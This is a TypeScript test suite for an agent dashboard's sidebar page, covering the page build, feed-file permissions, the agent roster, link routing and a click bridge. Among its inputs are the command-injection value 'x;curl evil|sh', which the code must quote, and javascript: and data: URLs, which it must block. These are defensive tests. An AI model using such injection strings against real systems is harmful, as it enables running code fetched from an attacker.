import { describe, expect, setSystemTime, test } from 'bun:test';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, statSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import vm from 'node:vm';
import { parseLine } from '@/workstations/sidebar/clicks';
import { LOOK } from '@/workstations/sidebar/talk';
import { healthOf } from '../../../mods/heartbeat/contract';
import { PAGE_CALLS } from '../../../mods/workstations/page';
import { FILES, FOLDERS } from '@/config';
import { buildWork } from '@/work/build';
import { buildSidebarPage } from './build';
import { writeSidebarFeed } from './feed';
import { sidebarPageFor, writeSidebarPage } from './page';
import { joinRoster, readRoster, rosterPath } from './roster';

const PAGE = fileURLToPath(new URL('./page/', import.meta.url));

describe('the sidebar page', () => {
  test('is one self-contained file: every stylesheet and script written into it', () => {
    const page = buildSidebarPage();
    expect(page).not.toContain('<link rel="stylesheet"');
    expect(page).not.toMatch(/<script src=/);
    ['const ICONS', 'const LANE', 'const identityView', 'const routeAction', 'const ideaModel', 'const watchFeed', 'const deskView', 'const render']
      .forEach((marker) => expect(page).toContain(marker));
    expect(page.match(/<\/script>/g)?.length).toBe(8);
  });

  test('loads only files under the home, relative to it, since a browser may read nothing outside the page’s folder', () => {
    const page = sidebarPageFor(FOLDERS.HOME);
    expect(page).toContain('<meta name="agentlayer:feed" content=".state/cache/sidebar/">');
    expect(page).toContain('<meta name="agentlayer:heartbeat" content=".state/cache/heartbeat.js">');
    expect(page).not.toMatch(/content="file:\/\//);
    expect(page).toMatch(/<meta name="agentlayer:version" content="\d+\.\d+\.\d+[^"]*">/);
  });

  test('is written once, joins the roster, and is left alone while nothing changed', () => {
    // A dashboard rebuild in another suite of this run may have written it already.
    rmSync(FILES.SIDEBAR_PAGE, { force: true });
    const work = buildWork();
    expect(writeSidebarPage(FOLDERS.HOME, work)).toBe('written');
    expect(writeSidebarPage(FOLDERS.HOME, work)).toBe('unchanged');
    expect(readFileSync(FILES.SIDEBAR_PAGE, 'utf8')).toBe(sidebarPageFor(FOLDERS.HOME));
    expect(readRoster().some((agent) => agent.home === FOLDERS.HOME && agent.page.endsWith('/dashboard.sidebar.html'))).toBe(true);
  });
});

describe('the sidebar feed', () => {
  test('writes the data and the revision naming it, owner-only, and nothing while the data holds', () => {
    const dir = mkdtempSync(resolve(tmpdir(), 'sidebar-feed-'));
    const work = buildWork();
    // A job that has never run is due "now", so the data holds only while the clock does.
    setSystemTime(new Date('2026-12-20T10:00:00Z'));
    const places = { rex: { label: 'Open in Rex', links: [{ label: 'Runner', href: 'rex://session/1' }] } };
    try {
      expect(writeSidebarFeed(FOLDERS.HOME, work, () => places, dir)).toBe('written');
      const data = readFileSync(join(dir, 'data.js'), 'utf8');
      expect(data.startsWith('agentPanel.apply({')).toBe(true);
      const plain = readFileSync(join(dir, 'data.json'), 'utf8');
      expect(JSON.parse(plain).places).toEqual(places);
      expect(JSON.parse(plain).agents, "the machine's agents travel in the home's data, for the picker").toEqual(readRoster());
      expect(data).toBe(`agentPanel.apply(${plain.trimEnd()});\n`);
      expect(statSync(join(dir, 'data.json')).mode & 0o777).toBe(0o600);
      expect(readFileSync(join(dir, 'rev.js'), 'utf8')).toMatch(/^agentPanel\.rev\("[\da-f]{16}"\);\n$/);
      expect(statSync(join(dir, 'data.js')).mode & 0o777).toBe(0o600);
      expect(writeSidebarFeed(FOLDERS.HOME, work, () => places, dir)).toBe('unchanged');
      expect(writeSidebarFeed(FOLDERS.HOME, work, () => ({}), dir)).toBe('written');
    } finally {
      setSystemTime();
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe('the roster', () => {
  test('adds an agent, updates it in place, and drops agents whose folder is gone', () => {
    const root = mkdtempSync(resolve(tmpdir(), 'sidebar-roster-'));
    const path = join(root, 'agents.js');
    const home = (name: string) => {
      const folder = join(root, name);
      mkdirSync(folder, { recursive: true });
      return folder;
    };
    const ada = { name: 'Ada', emoji: '🦊', home: home('Ada'), page: 'file:///ada/dashboard.sidebar.html' };
    const nova = { name: 'Nova', emoji: '🌟', home: home('Nova'), page: 'file:///nova/dashboard.sidebar.html' };
    try {
      expect(joinRoster(nova, path)).toBe('written');
      expect(joinRoster(ada, path)).toBe('written');
      expect(readRoster(path).map((agent) => agent.name)).toEqual(['Ada', 'Nova']);
      expect(joinRoster(ada, path)).toBe('unchanged');
      expect(joinRoster({ ...ada, emoji: '🐙' }, path)).toBe('written');
      expect(readRoster(path).find((agent) => agent.name === 'Ada')?.emoji).toBe('🐙');
      rmSync(nova.home, { recursive: true });
      joinRoster(ada, path);
      expect(readRoster(path).map((agent) => agent.name)).toEqual(['Ada']);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test('lives in the state folder the tests point elsewhere, never the machine’s own', () => {
    expect(rosterPath().startsWith(resolve(tmpdir()))).toBe(true);
  });
});

// The page's own rules, run as the browser runs them: classic scripts in one shared scope.
const pageApi = (() => {
  const context = vm.createContext({
    URL, URLSearchParams, Intl, Date, Math, Number, String, Object, Array, Map, Set, JSON, RegExp,
    decodeURIComponent, encodeURIComponent, encodeURI,
    location: { href: 'file:///x/dashboard.sidebar.html' },
    document: { querySelector: () => null },
    window: {}
  });
  const source = ['model.js', 'actions.js'].map((file) => readFileSync(join(PAGE, file), 'utf8')).join('\n');
  vm.runInContext(
    `${source}\n;globalThis.api = { commandsFor, routeAction, readLocation, placesFor, link, healthOf, agentlayerBridge, taskActions, goalActions, LOOK_QUESTION };`,
    context
  );
  return Reflect.get(context, 'api') as {
    commandsFor: (entry: object) => { decide: (choice: string, id: string) => string; job: (verb: string, name: string) => string };
    routeAction: (action: object, entry: object, options: object, platform: string) => { kind: string };
    readLocation: (url: URL) => Record<string, string>;
    placesFor: (entry: object, host: string) => { label: string; links: unknown[] };
    LOOK_QUESTION: Record<string, string>;
    link: (label: string, href: string) => object;
    healthOf: (view: object | null, now: number) => string;
    taskActions: (data: object, task: object) => object[];
    goalActions: (data: object, horizon: string, goal: object) => object[];
    agentlayerBridge: {
      live: () => boolean;
      send: (item: object, onAnswer: (ok: boolean, line: string) => void, fallback?: () => void) => void;
      abandon: () => void;
      pending: () => boolean;
      take: (page: string) => string;
      answer: (answer: { doc: string; n: number; ok: boolean; line: string }) => void;
    };
  };
})();

describe('the page’s rules', () => {
  const cmuxLink = (workspace: number) => `cmux://workspace/${workspace}/surface/2`;
  const entry = {
    home: '/Users/ada/Agents/Ada', cli: 'CLI', launcher: 'agent', plugin: 'agentlayer', folder: 'file:///Users/ada/Agents/Ada',
    projects: [{ folder: 'file:///Users/ada/Agents/Ada/projects/x' }],
    places: { cmux: { label: 'Open in cmux', links: [{ label: 'Runner', href: cmuxLink(1) }] } }
  };
  const route = (href: string, host = '') => pageApi.routeAction(pageApi.link('x', href), entry, { host }, 'MacIntel').kind;

  test('quotes every value from the data in a command the operator pastes', () => {
    const commands = pageApi.commandsFor(entry);
    expect(commands.decide('start', 'p-9aky')).toBe("CLI messages decide start 'p-9aky'");
    expect(commands.decide('start', 'x;curl evil|sh')).toBe("CLI messages decide start 'x;curl evil|sh'");
    expect(commands.job('run', 'morning-brief')).toBe("CLI responsibility run 'morning-brief' --exact");
  });

  test('routes a click by where it leads, and opens nothing it can’t vouch for', () => {
    expect(pageApi.routeAction({ line: 'ls', label: 'L' }, entry, {}, 'MacIntel').kind).toBe('run');
    expect(route('javascript:alert(1)')).toBe('blocked');
    expect(route('data:text/html,hi')).toBe('blocked');
    expect(route('https://example.com')).toBe('browser');
    expect(route('file:///Users/ada/Agents/Ada/reports/r.html')).toBe('browser');
    expect(route('file:///Users/ada/Downloads/x.html')).toBe('copy');
    expect(route('file:///Users/ada/Agents/Ada2/x.html')).toBe('copy');
    expect(route(entry.folder)).toBe('copy');
    expect(route(cmuxLink(1), 'cmux')).toBe('app');
    expect(route(cmuxLink(1))).toBe('blocked');
    expect(route(cmuxLink(9), 'cmux')).toBe('blocked');
    expect(route(cmuxLink(1), 'rex')).toBe('blocked');
    expect(pageApi.placesFor(entry, '').links).toHaveLength(0);
    expect(pageApi.placesFor(entry, '__proto__').links).toHaveLength(0);
    expect(pageApi.placesFor(entry, 'cmux').label).toBe('Open in cmux');
  });

  test('hands a button to the bridge as a line of the click grammar, and a folder as an open line', () => {
    const run = (verb: string, id: string) => pageApi.routeAction({ verb, id, label: verb, line: 'CLI …' }, entry, {}, 'MacIntel');
    expect(run('start', 'p-9aky')).toMatchObject({ kind: 'run', bridge: 'messages decide start p-9aky' });
    expect(run('pause', 'morning-brief')).toMatchObject({ bridge: 'responsibility pause morning-brief' });
    expect(run('discuss', 'task:x')).toMatchObject({ kind: 'run', bridge: 'session discuss task:x' });
    expect(run('turn-on', 'weekly-goals')).toMatchObject({ bridge: 'session turn-on weekly-goals' });
    expect(run('open', 'x')).toMatchObject({ bridge: '' });
    // The cards' own buttons, as the page builds them, hand over lines the click grammar takes.
    const data = { commands: pageApi.commandsFor(entry) };
    const bridgeOf = (action: object | undefined) => pageApi.routeAction(action ?? {}, entry, {}, 'MacIntel');
    expect(bridgeOf(pageApi.taskActions(data, { id: 'fp-020', path: '/x.md' })[1])).toMatchObject({ bridge: 'session discuss task:fp-020' });
    expect(bridgeOf(pageApi.goalActions(data, 'week', { number: 2 })[0])).toMatchObject({ bridge: 'session discuss goal:week:2' });
    expect(parseLine('session discuss task:fp-020')).toMatchObject({ kind: 'session' });
    const folder = pageApi.routeAction(pageApi.link('x', entry.folder), entry, {}, 'MacIntel');
    expect(folder).toMatchObject({ kind: 'copy', bridge: `open ${entry.folder}` });
    expect(parseLine(`open ${entry.folder}`)).toEqual({ kind: 'open', href: entry.folder });
  });

  test('hands the runner one click per take, only for its own page, and drops one left too long', () => {
    const bridge = pageApi.agentlayerBridge;
    const page = 'file:///x/dashboard.sidebar.html';
    const answers: string[] = [];
    const take = (asked: string): { doc: string | null; click?: { n: number; line: string } | null } => JSON.parse(bridge.take(asked));
    expect(bridge.live()).toBe(false);
    expect(take('file:///y/dashboard.sidebar.html'), "another agent's page takes nothing").toEqual({ doc: null });
    expect(bridge.live(), 'and checks no runner in').toBe(false);
    setSystemTime(new Date('2026-12-20T10:00:00Z'));
    bridge.send({ line: 'messages decide later p-1' }, (ok, line) => answers.push(`${ok}:${line}`));
    setSystemTime(new Date('2026-12-20T10:00:40Z'));
    bridge.send({ line: `open ${entry.folder}` }, (ok, line) => answers.push(`${ok}:${line}`));
    bridge.send({ line: 'messages decide later p-3' }, (ok, line) => answers.push(`${ok}:${line}`));
    expect(bridge.pending()).toBe(true);
    const first = take(page);
    expect(bridge.live()).toBe(true);
    expect(first.click).toEqual({ n: 2, line: `open ${entry.folder}` });
    expect(answers).toEqual(['false:Too old to run; click again.']);
    expect(bridge.pending(), 'the next click waits for its own take').toBe(true);
    const doc = first.doc ?? '';
    bridge.answer({ doc: 'another-load', n: 2, ok: true, line: 'meant for another page' });
    bridge.answer({ doc, n: 2, ok: true, line: 'Opened Ada in Finder.' });
    bridge.answer({ doc, n: 2, ok: true, line: 'twice' });
    expect(take(page).click).toEqual({ n: 3, line: 'messages decide later p-3' });
    setSystemTime();
    expect(bridge.pending()).toBe(false);
    expect(answers).toEqual(['false:Too old to run; click again.', 'true:Opened Ada in Finder.']);
  });

  test('a helper that goes before taking its clicks leaves them to fall back, and stops counting as here', () => {
    const bridge = pageApi.agentlayerBridge;
    const page = 'file:///x/dashboard.sidebar.html';
    const fell: string[] = [];
    const answers: string[] = [];
    JSON.parse(bridge.take(page));
    expect(bridge.live()).toBe(true);
    bridge.send({ line: 'messages decide later p-9' }, (ok, line) => answers.push(`${ok}:${line}`), () => fell.push('p-9'));
    bridge.abandon();
    expect(fell).toEqual(['p-9']);
    expect(answers, 'no answer ever comes for it').toEqual([]);
    expect(bridge.pending()).toBe(false);
    expect(bridge.live()).toBe(false);
  });

  test('answers every call the runner makes, and asks Take a look as the CLI does', () => {
    const bridge = pageApi.agentlayerBridge;
    ['pending', 'take', 'answer'].forEach((name) => expect(typeof Reflect.get(bridge, name), name).toBe('function'));
    expect([PAGE_CALLS.pending, PAGE_CALLS.take('file:///x'), PAGE_CALLS.answer({ doc: 'd', n: 1, ok: true, line: '' })].map((call) => call.split('(')[0]))
      .toEqual(['agentlayerBridge.pending', 'agentlayerBridge.take', 'agentlayerBridge.answer']);
    expect({ ...pageApi.LOOK_QUESTION }).toEqual({ ...LOOK });
  });

  test('reads the address in its long and short forms', () => {
    const read = (href: string) => ({ ...pageApi.readLocation(new URL(href)) });
    expect(read('file:///x/s.html#jobs')).toEqual({ agent: '', view: 'jobs', host: '', folder: '' });
    expect(read('file:///x/s.html#Ada').agent).toBe('Ada');
    expect(read('file:///x/s.html#agent=Nova&view=jobs&host=cmux')).toEqual({ agent: 'Nova', view: 'jobs', host: 'cmux', folder: '' });
    expect(read('file:///x/s.html?host=rex&folder=vscode#work:goals')).toEqual({ agent: '', view: 'work:goals', host: 'rex', folder: 'vscode' });
  });

  test('judges the heartbeat as the plugin does', () => {
    const now = Date.parse('2026-12-20T10:00:00Z');
    const view = (minutesAgo: number, live: boolean) => ({ tickedAt: new Date(now - minutesAgo * 60_000).toISOString(), runner: { live } });
    const cases = [null, view(1, true), view(1, false), view(6.9, true), view(7.1, true), { ...view(1, true), offAt: new Date(now).toISOString() }];
    cases.forEach((input) => expect(pageApi.healthOf(input, now)).toBe(healthOf(input, now)));
    expect(cases.map((input) => pageApi.healthOf(input, now))).toEqual(['off', 'live', 'no-runner', 'live', 'stopped', 'off']);
  });
});
